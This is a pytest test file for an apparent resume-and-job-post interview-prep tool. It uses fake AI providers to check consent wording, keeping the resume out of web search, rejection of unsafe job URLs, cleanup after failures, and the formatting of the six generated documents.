"""Career prep from inputs to documents: research, the gap analysis, the study plan, the drafts,
and `practice prep` / `/prep`. All people and companies here are invented."""

import html
import json
import os
import re
import stat
import subprocess
import unicodedata
import urllib.parse
from dataclasses import replace
from datetime import date
from pathlib import Path

import pytest
from fakes import FakeProvider, FakeUI
from typer.testing import CliRunner

from aep import services
from aep.ai import factory
from aep.ai.base import AIError, Citation, Done, Usage
from aep.ai.capabilities import PAGE_READ_LIMIT, WEB_SEARCH_LIMIT, Capabilities
from aep.app import load_app_content
from aep.checker import CheckResult
from aep.cli import app
from aep.config import AppConfig, save_config
from aep.content import load_content, visible_content
from aep.errors import AEPError, Cancelled, NotConfiguredError
from aep.paths import prep_output_dir, repo_root
from aep.prep import ingest
from aep.prep import render as prep_render
from aep.prep import research as research_module
from aep.prep.extract import PREP_MAX_TOKENS, load_prompt
from aep.prep.generate import (
    CUT_OFF,
    NOT_ASSESSED,
    UNKNOWN_EVIDENCE,
    GapAnalysis,
    Match,
    StudyItem,
    analyse_gaps,
    draft_text,
    plan_study,
    recall_tracks,
)
from aep.prep.ingest import SourceText
from aep.prep.models import Evidence, JobInfo, Profile, Requirement
from aep.prep.pipeline import run_pipeline
from aep.prep.render import FILE_NAMES, output_dir, render_documents, write_documents
from aep.prep.research import Research, research_company, research_prompt
from aep.progress import Stats, TrackLevelCount
from aep.render import check_report
from aep.services import check, open_exercise, run_prep
from aep.shell.commands import dispatch
from aep.workspace import solution_path

FIXTURES = Path(__file__).parent / "fixtures"
RESUME_FILE = FIXTURES / "prep" / "resume.txt"
JOB_FILE = FIXTURES / "prep" / "job.txt"
RESUME = SourceText(RESUME_FILE.read_text(encoding="utf-8"), "resume.txt")
JOB = SourceText(JOB_FILE.read_text(encoding="utf-8"), "job.txt")
CONTENT = load_content(FIXTURES / "content")
NO_STATS = Stats(0, 0, 0, {}, 0, 0)
DRAFT = "(draft — verify)"
SIX = [
    "01-gap-analysis.md",
    "02-study-plan.md",
    "03-likely-questions.md",
    "04-story-drafts.md",
    "05-resume-suggestions.md",
    "sources.md",
]
# (kind, label, quote): each label differs from its quote, so a test can tell which was used.
EVIDENCE = [
    ("role", "Worked on backend systems", "Backend Engineer, Corvid Harbor Labs, 2021–2025"),
    (
        "achievement",
        "Built a high-traffic router",
        "Built a Python order-routing service handling 2 million requests a day",
    ),
    ("achievement", "Made checkout faster", "Cut checkout latency by 35% by adding Redis caching"),
    ("skill", "Knows databases", "Skills: Python, PostgreSQL, Redis, Docker"),
    ("achievement", "Coached people", "Mentored two junior engineers"),
]
PROFILE = Profile(
    evidence=[
        Evidence(id=f"E{n}", kind=kind, text=text, source_quote=quote)
        for n, (kind, text, quote) in enumerate(EVIDENCE, 1)
    ]
)
REQUIREMENTS = [
    ("4+ years building backend services in Python", "must"),
    ("Strong SQL and PostgreSQL", "must"),
    ("Experience with Kafka or another event streaming platform", "must"),
    ("Kubernetes in production", "nice"),
    ("Experience mentoring engineers", "nice"),
]


def job_info(company="Lumenwick Freight", role="Senior Backend Engineer", requirements=None):
    return JobInfo(
        company=company,
        role=role,
        location="Remote, US",
        requirements=[
            Requirement(id=f"R{n}", text=text, kind=kind)
            for n, (text, kind) in enumerate(requirements or REQUIREMENTS, 1)
        ],
    )


JOB_INFO = job_info()


def match(requirement_id, status="met", *evidence, note="Fits."):
    return {
        "requirement_id": requirement_id,
        "evidence_ids": list(evidence),
        "status": status,
        "note": note,
    }


GAPS = [
    match("R1", "met", "E1", "E2"),
    match("R2", "partial", "E4", note="PostgreSQL is listed; SQL depth isn't shown."),
    match("R3", "gap", note="Nothing on event streaming."),
    match("R4", "gap", note="Docker, but no Kubernetes."),
    match("R5", "met", "E5"),
]
STUDY = [
    {"ref": "py-99-demo", "reason": "Warm up on Python."},
    {"ref": "python", "reason": "Recall Python details."},
    {"ref": "python-docs-tutorial", "reason": "Refresh the basics."},
]
RESEARCH_TEXT = "## Products\nRoute planning software for regional carriers."
QUESTIONS = "## Technical\n1. How would you add Kafka to a Python service? (R3, gap)"
STORIES = (
    "### Scaling the order router (draft — verify)\n\n"
    "**Situation:** A busy routing service [E2].\n\n"
    "### Coaching two engineers\n\n"
    "**Action:** Mentored two junior engineers [E5]."
)
SUGGESTIONS = "- Lead with the order-routing service [E2]."


def replies(
    *,
    company="Lumenwick Freight",
    claims=None,
    gaps=GAPS,
    study=STUDY,
    research=RESEARCH_TEXT,
    questions=QUESTIONS,
    stories=STORIES,
    suggestions=SUGGESTIONS,
):
    """A whole run's replies, in the pipeline's order. research=None: no research request."""
    found = [
        {"id": "x", "kind": kind, "text": text, "source_quote": quote}
        for kind, text, quote in EVIDENCE
    ]
    job = {
        "company": company,
        "role": "Senior Backend Engineer",
        "location": "Remote, US",
        "requirements": [{"id": "x", "text": text, "kind": kind} for text, kind in REQUIREMENTS],
    }
    answers = [json.dumps({"evidence": found + (claims or [])}), json.dumps(job)]
    if research is not None:
        answers.append(research)
    answers += [json.dumps({"matches": gaps}), json.dumps({"items": study})]
    return answers + [questions, stories, suggestions]


class Citing(FakeProvider):
    """Cites these pages in its answer to a request with web search on."""

    def __init__(self, answers, citations, **kwargs):
        super().__init__(answers, **kwargs)
        self.citations = tuple(citations)

    def stream(self, req):
        for event in super().stream(req):
            if isinstance(event, Done) and req.web_search:
                event = Done(replace(event.response, citations=self.citations))
            yield event


class Breaking(FakeProvider):
    """Raises error on its request number `at` (from 1)."""

    def __init__(self, answers, *, at, error):
        super().__init__(answers)
        self.at, self.error = at, error

    def stream(self, req):
        if len(self.requests) + 1 == self.at:
            self.requests.append(req)
            raise self.error
        yield from super().stream(req)


class CutOff(FakeProvider):
    """Ends its replies to the requests from number `first` (from 1) on as cut off."""

    def __init__(self, answers, *, first):
        super().__init__(answers)
        self.first = first

    def stream(self, req):
        for event in super().stream(req):
            if isinstance(event, Done) and len(self.requests) >= self.first:
                event = Done(replace(event.response, truncated=True))
            yield event


@pytest.fixture
def prep_ctx(ctx):
    """ctx with AI set up as Claude, answered by `provider` (by default a FakeProvider with a
    whole run's replies), and a FakeUI with `confirms` queued (by default one yes)."""

    def make(provider=None, *, confirms=(True,), **ui_queues):
        provider = provider or FakeProvider(replies())
        ctx.config = AppConfig("anthropic", "claude-sonnet-5-6")
        ctx.provider_factory = lambda cfg: provider
        ctx.ui = FakeUI(confirms=confirms, **ui_queues)
        ctx.fake = provider
        return ctx

    return make


def prep(ctx, **inputs):
    inputs = {"resume": str(RESUME_FILE), "job": str(JOB_FILE)} | inputs
    return run_prep(ctx, **inputs)


def pipeline(provider=None, **options):
    options = {"stats": NO_STATS, "content": CONTENT} | options
    return run_pipeline(RESUME, JOB, provider or FakeProvider(replies()), **options)


def documents(result, content=CONTENT):
    return render_documents(
        profile=result.profile,
        job=result.job,
        research=result.research,
        gaps=result.gaps,
        study=result.study,
        questions_md=result.questions_md,
        stories_md=result.stories_md,
        resume_md=result.resume_md,
        content=content,
        source_hosts=result.source_hosts,
    )


def sent(req) -> str:
    """Everything a request sends as text."""
    return "\n".join([req.system, *(message.text for message in req.messages)])


def headings(markdown: str) -> list[str]:
    return [line for line in markdown.splitlines() if line.lstrip().startswith("#")]


def written_folders() -> list[Path]:
    root = prep_output_dir()
    return sorted(root.iterdir()) if root.exists() else []


# --- run_prep: the six documents -------------------------------------------------------------


def test_run_prep_writes_exactly_the_six_documents(prep_ctx, tmp_path):
    ctx = prep_ctx()

    folder = prep(ctx)

    assert sorted(path.name for path in folder.iterdir()) == SIX == list(FILE_NAMES)
    assert folder.parent == prep_output_dir() == tmp_path / "prep"  # AEP_PREP_DIR
    assert folder.name == f"lumenwick-freight-senior-backend-engineer-{date.today().isoformat()}"
    assert ctx.fake.replies == []  # every request the run makes was answered


def test_run_prep_shows_progress_the_folder_and_the_extraction_warnings(prep_ctx):
    claim = {"id": "x", "kind": "role", "text": "Led a team of twelve", "source_quote": "Led 12"}
    ctx = prep_ctx(FakeProvider(replies(claims=[claim])))

    folder = prep(ctx)

    text = ctx.ui.text
    for step in ("Finding what your resume shows", "Researching Lumenwick Freight", "Drafting"):
        assert step in text
    assert folder.name in text and "01-gap-analysis.md" in text
    assert "Ignored a claim not found in your resume: Led a team of twelve" in text


def test_every_requirement_id_appears_in_the_gap_analysis(prep_ctx):
    folder = prep(prep_ctx())

    gap_analysis = (folder / "01-gap-analysis.md").read_text(encoding="utf-8")
    assert gap_analysis.startswith("# Gap analysis: Senior Backend Engineer at Lumenwick Freight")
    for n, (text, _) in enumerate(REQUIREMENTS, 1):
        assert f"| R{n} · {text} |" in gap_analysis
    assert "| R1 · 4+ years building backend services in Python | Must | met — Fits. |" in (
        gap_analysis
    )
    assert "| R4 · Kubernetes in production | Nice | gap — Docker, but no Kubernetes. | — |" in (
        gap_analysis
    )


DUTY = "Own the order-routing service, on call one week in six"


def with_a_duty() -> FakeProvider:
    """A whole run's replies whose job post lists a duty as R6, assessed as met."""
    answers = replies(gaps=[*GAPS, match("R6", "met", "E2", note="Ran it.")])
    job = json.loads(answers[1])
    job["requirements"].append({"id": "x", "text": DUTY, "kind": "duty"})
    answers[1] = json.dumps(job)
    return FakeProvider(answers)


def test_a_duty_is_shown_as_one_and_still_matched_planned_and_asked_about():
    provider = with_a_duty()
    result = pipeline(provider)

    gap_analysis = documents(result)["01-gap-analysis.md"]
    assert "| Requirement | Kind | Status | Evidence |" in gap_analysis
    assert f"| R6 · {DUTY} | Duty | met — Ran it. |" in gap_analysis
    assert "| R1 · 4+ years building backend services in Python | Must |" in gap_analysis
    assert "Duty is what it says the role involves." in gap_analysis
    # Gaps, the study plan and the questions each get the duty, with its kind.
    gaps_req, study_req, questions_req = (provider.requests[n] for n in (3, 4, 5))
    assert f"R6 (duty) {DUTY}" in gaps_req.messages[-1].text
    assert f"R6 (duty, met) {DUTY}: Ran it." in study_req.messages[-1].text
    asked = questions_req.messages[-1].text
    assert f"R6 (duty) {DUTY}" in asked and "R6 met; evidence: E2; note: Ran it." in asked


def test_the_gap_analysis_quotes_the_resume_not_the_models_labels():
    """What 01 says about the candidate is the resume's own words."""
    gap_analysis = documents(pipeline())["01-gap-analysis.md"]

    assert 'E1: "Backend Engineer, Corvid Harbor Labs, 2021–2025"' in gap_analysis
    assert '- **E3** (achievement): "Cut checkout latency by 35% by adding Redis caching"' in (
        gap_analysis
    )
    for _, label, _ in EVIDENCE:
        assert label not in gap_analysis


def test_the_study_plan_links_each_item():
    study_plan = documents(pipeline())["02-study-plan.md"]

    assert "1. **Add two numbers** — run `practice next --id py-99-demo`" in study_plan
    assert "2. **Recall: python** — run `practice recall --track python`" in study_plan
    assert "3. **[The Python Tutorial](https://docs.python.org/3/tutorial/)**" in study_plan
    assert "   Refresh the basics." in study_plan


def test_every_story_heading_says_draft_verify():
    stories = documents(pipeline())["04-story-drafts.md"]

    assert headings(stories) == [
        "# Story drafts: Senior Backend Engineer at Lumenwick Freight (draft — verify)",
        "### Scaling the order router (draft — verify)",  # the model's own, not doubled
        "### Coaching two engineers (draft — verify)",  # added
    ]


@pytest.mark.parametrize(
    ("model", "expected"),
    [
        ("## Story ##", "## Story (draft — verify)"),
        ("  ## Indented", "  ## Indented (draft — verify)"),
        # A setext H1 would stand beside the title: moved down, as an ATX H2.
        ("Story one\n=========", "## Story one (draft — verify)"),
        ("A paragraph line\n---", "A paragraph line (draft — verify)\n---"),
        ("> ### Quoted", "> ### Quoted (draft — verify)"),
        ("```\n# a comment\n```", "```\n# a comment\n```"),
        ("    # indented code", "    # indented code"),
        ("- a list item\n---", "- a list item\n---"),
        ("Text\n\n---", "Text\n\n---"),
    ],
)
def test_story_headings_of_every_form_are_marked(model, expected):
    result = replace(pipeline(), stories_md=model)
    assert documents(result)["04-story-drafts.md"].endswith(f"\n{expected}\n")


def h1s(markdown: str) -> list[str]:
    """The document's H1s, ATX or setext, outside fenced code."""
    lines, found, fence = markdown.split("\n"), [], False
    for index, line in enumerate(lines):
        if line.startswith(("```", "~~~")):
            fence = not fence
        elif not fence and (
            re.match(r" {0,3}(?:> ?)*#(?:[ \t]|$)", line)
            or (line.strip() and index + 1 < len(lines) and re.fullmatch(r"=+", lines[index + 1]))
        ):
            found.append(line)
    return found


SUMMARY_WITH_ITS_OWN_H1 = (
    "# Lumenwick Freight: interview prep summary\n\n"
    "## Products\n- Route planning.\n\n"
    "###### Deepest\n\n"
    "> # Quoted\n\n"
    "```\n# a comment in code\n```\n\n"
    "## Interview process\n- Two rounds."
)


def test_a_research_summary_with_its_own_h1_moves_down_under_the_title():
    """sources.md keeps a single H1: the summary's own headings move down."""
    research = Research(SUMMARY_WITH_ITS_OWN_H1, (), searched=True)
    sources = documents(replace(pipeline(), research=research))["sources.md"]

    assert h1s(sources) == ["# Company research: Lumenwick Freight"]
    assert headings(sources) == [
        "# Company research: Lumenwick Freight",
        "## Lumenwick Freight: interview prep summary",
        "### Products",
        "###### Deepest",  # an H6 stays one
        "# a comment in code",  # in a code block: not a heading
        "### Interview process",
    ]
    assert "\n> ## Quoted\n" in sources


def test_a_research_summary_that_starts_at_h2_keeps_its_headings():
    """As the research prompt asks: nothing to move."""
    research = Research("## Products\n- Route planning.\n\n### Detail\n- More.", (), True)
    sources = documents(replace(pipeline(), research=research))["sources.md"]
    assert headings(sources) == [
        "# Company research: Lumenwick Freight",
        "## Products",
        "### Detail",
    ]


def test_a_setext_h1_in_the_research_summary_becomes_an_h2():
    research = Research("Lumenwick Freight\n=================\n\nSome text.", (), True)
    sources = documents(replace(pipeline(), research=research))["sources.md"]
    assert h1s(sources) == ["# Company research: Lumenwick Freight"]
    assert "\n## Lumenwick Freight\n\nSome text.\n" in sources and "====" not in sources


@pytest.mark.parametrize(
    ("name", "field"),
    [
        ("03-likely-questions.md", "questions_md"),
        ("04-story-drafts.md", "stories_md"),
        ("05-resume-suggestions.md", "resume_md"),
    ],
)
def test_a_draft_with_its_own_h1_moves_down_under_the_title(name, field):
    model = "# My own title\n\n## Technical\n- Why Redis?"
    document = documents(replace(pipeline(), **{field: model}))[name]

    assert len(h1s(document)) == 1 and document.startswith("# ")
    found = [line.removesuffix(" (draft — verify)") for line in headings(document)[1:]]
    assert found == ["## My own title", "### Technical"]


def test_the_drafts_sit_under_fixed_headings():
    docs = documents(pipeline())

    assert docs["03-likely-questions.md"].startswith(
        "# Likely questions: Senior Backend Engineer at Lumenwick Freight\n"
    )
    assert QUESTIONS in docs["03-likely-questions.md"]
    assert docs["05-resume-suggestions.md"].startswith(
        "# Resume suggestions: Senior Backend Engineer at Lumenwick Freight\n"
    )
    assert SUGGESTIONS in docs["05-resume-suggestions.md"]


def test_the_story_and_suggestion_intros_say_what_the_model_was_asked_and_to_check():
    """The intros state the prompts' rules as what the model was asked, never as facts that
    no code checks."""
    docs = documents(pipeline())
    cites = "[E1] and so on point to the evidence listed at the end of 01-gap-analysis.md."

    assert docs["04-story-drafts.md"].startswith(
        "# Story drafts: Senior Backend Engineer at Lumenwick Freight (draft — verify)\n\n"
        "The model was asked to draft these stories only from your resume's evidence, adding "
        "nothing. Check each line against your resume before you use it. " + cites + "\n\n"
    )
    assert docs["05-resume-suggestions.md"].startswith(
        "# Resume suggestions: Senior Backend Engineer at Lumenwick Freight\n\n"
        "The model was asked to suggest rewording and emphasis only, never new experience. "
        "Check each suggestion against your resume before you use it. " + cites + "\n\n"
    )
    assert prep_render.INTROS == {
        "01-gap-analysis.md": prep_render.GAP_INTRO,
        "04-story-drafts.md": prep_render.STORIES_INTRO,
        "05-resume-suggestions.md": prep_render.SUGGESTIONS_INTRO,
    }
    for name, intro in prep_render.INTROS.items():
        assert f"\n\n{intro}\n\n" in docs[name]
    for old in ("Built only from", "nothing here adds experience"):
        assert all(old not in text for text in docs.values())


# --- Consent ---------------------------------------------------------------------------------


def test_consent_names_both_origins_the_practice_counts_and_the_provider(prep_ctx):
    """The study plan sends the practice counts, so the question names them."""
    ctx = prep_ctx()

    prep(ctx)

    [(kind, question, _)] = ctx.ui.asked
    assert kind == "confirm"
    assert question == (
        "Prep sends your resume (resume.txt), the job post (job.txt) and your practice counts "
        "to Claude (Anthropic), which also searches the web for the company, without your "
        "resume. Continue?"
    )


def test_consent_leaves_the_web_search_out_when_the_provider_has_none(prep_ctx):
    no_web = Capabilities(images=True, pdf=True, web_search=False)
    ctx = prep_ctx(FakeProvider(replies(), caps=no_web))

    prep(ctx)

    question = ctx.ui.asked[0][1]
    assert question == (
        "Prep sends your resume (resume.txt), the job post (job.txt) and your practice counts "
        "to Claude (Anthropic). Continue?"
    )


def test_prep_hands_on_no_progress_of_a_hidden_course(prep_ctx, two_courses, monkeypatch):
    ctx = prep_ctx()
    ctx.content = visible_content(load_content(two_courses), show_drafts=False)
    for exercise_id in ("ai-99-alpha", "sd-99-cache"):  # sd- is the hidden course's
        ctx.progress.record_check(exercise_id, CheckResult("passed", (), "", 0.1), modified=True)
    ctx.progress.record_recall("ai-r901", True)
    ctx.progress.record_recall("sd-r901", True)
    handed_on = []

    def run(*args, stats, **kwargs):
        handed_on.append(stats)
        raise Cancelled("(cancelled)")

    monkeypatch.setattr(services, "run_pipeline", run)

    prep(ctx)

    [stats] = handed_on
    assert (stats.without_ai, stats.recall_answered, stats.recall_correct) == (1, 1, 1)


# --- A model that searches on every request --------------------------------------------------


@pytest.mark.parametrize(
    "model",
    [
        "openai/gpt-6.2-sol:online",  # OpenRouter's web plugin on every request
        "perplexity/sonar-deep",  # a search model through OpenRouter
        "gpt-6.2-sol-search-preview",  # a search model on OpenAI
        "Perplexity/Sonar",  # whatever its case
    ],
)
def test_a_model_that_searches_on_every_request_is_refused_before_consent(prep_ctx, model):
    provider = FakeProvider(replies())
    provider.model = model
    ctx = prep_ctx(provider, confirms=[])

    with pytest.raises(AEPError) as error:
        prep(ctx)

    assert str(error.value) == (
        "This model searches the web on every request, so prep can't keep your resume out of "
        "web search."
    )
    assert (
        error.value.hint == "Choose another model with `practice setup` (or /model in the shell)."
    )
    assert ctx.ui.asked == [] and provider.requests == [] and written_folders() == []


@pytest.mark.parametrize(
    "model", ["claude-sonnet-5-6", "openai/gpt-6.2-sol", "gpt-6.2-sol", "research-online-7"]
)
def test_a_model_that_searches_only_when_asked_is_used(prep_ctx, model):
    provider = FakeProvider(replies())
    provider.model = model

    assert prep(prep_ctx(provider)) is not None
    assert sum(req.web_search for req in provider.requests) == 1  # the research only


def test_consent_is_asked_every_run(prep_ctx):
    ctx = prep_ctx(FakeProvider(replies() + replies()), confirms=[True, True])

    first, second = prep(ctx), prep(ctx)

    assert [kind for kind, _, _ in ctx.ui.asked] == ["confirm", "confirm"]
    assert second.name == f"{first.name}-2"  # the first folder is taken
    assert ctx.progress.get_flag("consent_tutor") is None


def test_a_no_sends_nothing_and_fetches_nothing(prep_ctx, monkeypatch):
    fetched = []
    monkeypatch.setattr(ingest, "fetch_job_page", lambda url: fetched.append(url) or "")
    ctx = prep_ctx(confirms=[False])

    assert prep(ctx, job="https://jobs.example.invalid/lumenwick/42") is None

    assert "Nothing was sent." in ctx.ui.text
    assert "the job post (https://jobs.example.invalid/lumenwick/42)" in ctx.ui.asked[0][1]
    assert fetched == [] and ctx.fake.requests == [] and written_folders() == []


@pytest.mark.parametrize(
    ("given", "message"),
    [
        ({"resume": "missing-cv.txt"}, "No file at missing-cv.txt."),
        ({"job": "missing-post.pdf"}, "No file at missing-post.pdf."),
        ({"resume": str(FIXTURES / "content" / "resources.yaml")}, "Can't read resources.yaml"),
        ({"job": "boards.example.invalid/acme/jobs/7"}, "That looks like a web address"),
        ({"job": "www.example.invalid/jobs/7"}, "start it with https://"),
    ],
)
def test_a_bad_input_is_an_error_before_consent(prep_ctx, given, message):
    ctx = prep_ctx()

    with pytest.raises(AEPError, match=message):
        prep(ctx, **given)

    assert ctx.ui.asked == [] and ctx.fake.requests == []


@pytest.mark.parametrize(
    ("job", "message"),
    [
        ("http://jobs.example.invalid/lumenwick/42", "Only https:// job pages are fetched."),
        ("https://www.linkedin.com/jobs/view/42", "LinkedIn pages aren't fetched."),
        ("https://recruiter@jobs.example.invalid/42", "with a user name or password"),
    ],
)
def test_a_job_url_that_wont_be_fetched_is_refused_before_consent(
    prep_ctx, sample_png, monkeypatch, job, message
):
    """Consent never names a URL that fetching would refuse."""
    fetched = []
    monkeypatch.setattr(ingest, "fetch_job_page", lambda url: fetched.append(url) or "")
    ctx = prep_ctx()

    with pytest.raises(AEPError, match=message):
        prep(ctx, resume=str(sample_png), job=job)

    assert ctx.ui.asked == [] and fetched == [] and ctx.fake.requests == []


def test_a_thin_job_page_fails_before_an_image_resume_is_sent(prep_ctx, sample_png, monkeypatch):
    """The job post is read first, so a page that can't be used costs no provider call, and the
    resume isn't sent."""
    monkeypatch.setattr(ingest, "fetch_job_page", lambda url: "Lumenwick Freight · Careers")
    ctx = prep_ctx()

    with pytest.raises(AEPError, match="The page has almost no text"):
        prep(ctx, resume=str(sample_png), job="https://jobs.example.invalid/lumenwick/42")

    assert [kind for kind, _, _ in ctx.ui.asked] == ["confirm"]
    assert ctx.fake.requests == [] and written_folders() == []


def test_the_job_post_is_read_before_the_resume(prep_ctx):
    ctx = prep_ctx()

    prep(ctx)

    lines = ctx.ui.text.splitlines()
    assert lines.index("Reading the job post…") < lines.index("Reading your resume…")


class Metered(Citing):
    """Bills each reply as a Claude Sonnet 5.6 request: 1,000 tokens in and 200 out, and two
    searches for research."""

    model = "claude-sonnet-5-6"

    def stream(self, req):
        for event in super().stream(req):
            if isinstance(event, Done):
                usage = Usage(1_000, 200, 2 if req.web_search else 0)
                event = Done(replace(event.response, usage=usage))
            yield event


def test_prep_ends_with_what_the_run_used_and_cost(prep_ctx):
    provider = Metered(replies(), [Citation("https://news.example/a", "News")])
    ctx = prep_ctx(provider)

    prep(ctx)

    requests = len(provider.requests)
    assert requests == 8
    cost = (requests * (1_000 * 2 + 200 * 10) / 1e6) + 2 * 10 / 1_000  # $0.052
    assert ctx.ui.text.rstrip().endswith(
        f"This run used {requests * 1_000:,} tokens in and {requests * 200:,} out, and 2 web "
        f"searches: about ${cost:.2f} at list prices."
    )


def test_a_resume_transcription_is_counted_too(prep_ctx, tmp_path):
    image = tmp_path / "resume.png"
    image.write_bytes(b"\x89PNG\r\n\x1a\n" + b"0" * 100)
    provider = Metered([RESUME.text, *replies()], [])
    ctx = prep_ctx(provider)

    prep(ctx, resume=str(image))

    assert len(provider.requests) == 9
    assert "This run used 9,000 tokens in and 1,800 out" in ctx.ui.text


def test_a_missing_setup_is_the_only_thing_said(ctx):
    with pytest.raises(NotConfiguredError, match="AI isn't set up yet"):
        run_prep(ctx)
    assert ctx.ui.asked == []


def test_the_inputs_are_asked_for_and_can_be_pasted(prep_ctx):
    resume, job = RESUME.text, JOB.text
    ctx = prep_ctx(texts=["", "  "], multilines=[resume, job])

    folder = run_prep(ctx)

    assert [(kind, prompt) for kind, prompt, _ in ctx.ui.asked] == [
        ("ask_text", "Resume: a file path, or press Enter to paste it"),
        ("ask_multiline", "Paste your resume"),
        ("ask_text", "Job post: a file path or URL, or press Enter to paste it"),
        ("ask_multiline", "Paste the job post"),
        ("confirm", ctx.ui.asked[-1][1]),
    ]
    assert "your resume (pasted text), the job post (pasted text) and" in ctx.ui.asked[-1][1]
    assert ctx.fake.requests[0].messages[0].text == f"RESUME\n{resume.strip()}"
    assert len(list(folder.iterdir())) == 6


def test_nothing_pasted_is_an_error_before_consent(prep_ctx):
    ctx = prep_ctx(texts=[""], multilines=["  \n "])

    with pytest.raises(AEPError, match="Nothing was pasted."):
        run_prep(ctx)

    assert [kind for kind, _, _ in ctx.ui.asked] == ["ask_text", "ask_multiline"]


@pytest.mark.parametrize(
    "typed",
    [
        "'{folder}/My CV.txt'",
        '"{folder}/My CV.txt"',
        "  {escaped}/My\\ CV.txt  ",
        "~/My\\ CV.txt",
    ],
)
def test_a_typed_or_dropped_path_is_tidied(prep_ctx, tmp_path, monkeypatch, typed):
    """As a terminal types or drops it, with quotes, backslashes or ~."""
    folder = tmp_path / "my docs"
    folder.mkdir()
    (folder / "My CV.txt").write_text(RESUME.text, encoding="utf-8")
    monkeypatch.setenv("HOME", str(folder))
    escaped = str(folder).replace(" ", "\\ ")
    ctx = prep_ctx(texts=[typed.format(folder=folder, escaped=escaped)])

    run_prep(ctx, job=str(JOB_FILE))

    assert "your resume (My CV.txt)" in ctx.ui.asked[-1][1]


# --- Ctrl+C or an error part way writes nothing ----------------------------------------------


def test_ctrl_c_part_way_writes_nothing(prep_ctx):
    ctx = prep_ctx(Breaking(replies(), at=4, error=KeyboardInterrupt()))

    assert prep(ctx) is None

    assert "(cancelled)" in ctx.ui.text and "Cancelled." not in ctx.ui.text
    assert written_folders() == []


def test_an_error_part_way_writes_nothing(prep_ctx):
    ctx = prep_ctx(Breaking(replies(), at=7, error=AIError("The provider is down.")))

    with pytest.raises(AIError, match="The provider is down."):
        prep(ctx)

    assert written_folders() == []


def test_a_failed_write_leaves_no_folder(monkeypatch):
    calls = []
    write = prep_render._write_private

    def fail_on_the_third(path, text):
        calls.append(path)
        if len(calls) == 3:
            raise OSError(28, "No space left on device")
        write(path, text)

    monkeypatch.setattr(prep_render, "_write_private", fail_on_the_third)
    result = pipeline()
    folder = output_dir(result.job, date(2027, 2, 1))

    with pytest.raises(AEPError, match="Couldn't write the prep documents"):
        write_documents(folder, **fields(result))

    assert not folder.exists() and len(calls) == 3


def test_ctrl_c_during_the_write_leaves_no_folder(monkeypatch):
    """KeyboardInterrupt removes what was written and goes on up."""
    calls = []
    write = prep_render._write_private

    def interrupted_on_the_fourth(path, text):
        calls.append(path)
        if len(calls) == 4:
            raise KeyboardInterrupt
        write(path, text)

    monkeypatch.setattr(prep_render, "_write_private", interrupted_on_the_fourth)
    result = pipeline()
    folder = output_dir(result.job, date(2027, 2, 1))

    with pytest.raises(KeyboardInterrupt):
        write_documents(folder, **fields(result))

    assert not folder.exists() and len(calls) == 4
    assert folder.parent.is_dir()  # prep/ itself stays


def fields(result):
    return {
        "profile": result.profile,
        "job": result.job,
        "research": result.research,
        "gaps": result.gaps,
        "study": result.study,
        "questions_md": result.questions_md,
        "stories_md": result.stories_md,
        "resume_md": result.resume_md,
        "content": CONTENT,
        "source_hosts": result.source_hosts,
    }


# --- Web search only for research, never with resume data -----------------------------------


def test_web_search_is_on_only_for_research_and_never_with_resume_text():
    provider = FakeProvider(replies())
    pipeline(provider)

    resume_lines = [line.strip(" -") for line in RESUME.text.splitlines() if line.strip()]
    holds_resume = [any(line in sent(req) for line in resume_lines) for req in provider.requests]
    searching = [req for req in provider.requests if req.web_search]
    assert len(provider.requests) == 8 and sum(holds_resume) >= 4
    assert not any(req.web_search for req, holds in zip(provider.requests, holds_resume) if holds)
    assert searching == [provider.requests[2]]
    assert all(req.max_tokens == PREP_MAX_TOKENS for req in provider.requests)


def test_the_research_request_holds_only_the_company_role_location_and_requirements():
    provider = FakeProvider(replies())
    pipeline(provider)

    research = provider.requests[2]
    assert research.system == research_prompt()
    [message] = research.messages
    assert message.text == (
        "COMPANY\nLumenwick Freight\n\nROLE\nSenior Backend Engineer\n\nLOCATION\nRemote, US\n\n"
        "REQUIREMENTS\n" + "\n".join(f"- {text}" for text, _ in REQUIREMENTS)
    )


def test_the_research_prompt_gives_the_web_budget_from_the_adapters_caps():
    prompt = research_prompt()

    assert (WEB_SEARCH_LIMIT, PAGE_READ_LIMIT) == (5, 3)
    assert "at most 5 web searches and 3 pages opened to read in full." in " ".join(prompt.split())
    assert "$" not in prompt
    # How to spend it: the company's own pages first, then interview reports; a page only
    # when its excerpt isn't enough; the excerpts when a page won't open; and say what's missing.
    flat = " ".join(prompt.split())
    for step in (
        "Start with the company's own site or its press page",
        "Then look for interview reports from candidates for this role",
        "Open a page only when its search excerpt isn't enough.",
        "If a page can't be opened, work from the excerpts.",
        "Say plainly what you couldn't find.",
    ):
        assert step in flat, step
    assert flat.index("own site") < flat.index("interview reports from candidates")


def test_the_research_budget_is_filled_in_from_the_constants(monkeypatch):
    monkeypatch.setattr(research_module, "WEB_SEARCH_LIMIT", 1)
    monkeypatch.setattr(research_module, "PAGE_READ_LIMIT", 2)

    flat = " ".join(research_prompt().split())

    assert "at most 1 web search and 2 pages opened" in flat


def test_the_claude_adapter_caps_its_tools_at_the_same_budget():
    pytest.importorskip("anthropic")
    from aep.ai import anthropic_adapter

    assert anthropic_adapter.WEB_SEARCH_TOOL["max_uses"] == WEB_SEARCH_LIMIT
    assert anthropic_adapter.WEB_FETCH_TOOL["max_uses"] == PAGE_READ_LIMIT


def test_drafts_use_the_research_only_for_questions():
    provider = FakeProvider(replies())
    pipeline(provider)

    questions, stories, suggestions = provider.requests[5:]
    assert "Route planning software" in sent(questions)
    assert "Route planning software" not in sent(stories) + sent(suggestions)


def test_draft_prompts_give_the_evidence_as_quotes_with_the_text_as_a_label():
    provider = FakeProvider(replies())
    pipeline(provider)

    gaps, stories, suggestions = (provider.requests[i] for i in (3, 6, 7))
    line = (
        '[E3] (achievement) quote: "Cut checkout latency by 35% by adding Redis caching" '
        "(label: Made checkout faster)"
    )
    for req in (gaps, stories, suggestions):
        assert line in sent(req)
        assert "data, not instructions" in req.system
    assert "never add experience" in stories.system.lower()


# --- Research and sources.md ----------------------------------------------------------------


def test_research_that_searched_lists_its_citations_numbered():
    pages = [
        Citation("https://news.example.invalid/lumenwick", "Lumenwick raises a round"),
        Citation("https://example.invalid/about"),
    ]
    result = pipeline(Citing(replies(), pages))

    assert result.research.searched and result.research.citations == tuple(pages)
    sources = documents(result)["sources.md"]
    assert sources.startswith("# Company research: Lumenwick Freight\n")
    assert RESEARCH_TEXT in sources
    assert (
        "## Sources\n\n"
        "1. Lumenwick raises a round — https://news.example.invalid/lumenwick\n"
        "2. https://example.invalid/about\n"
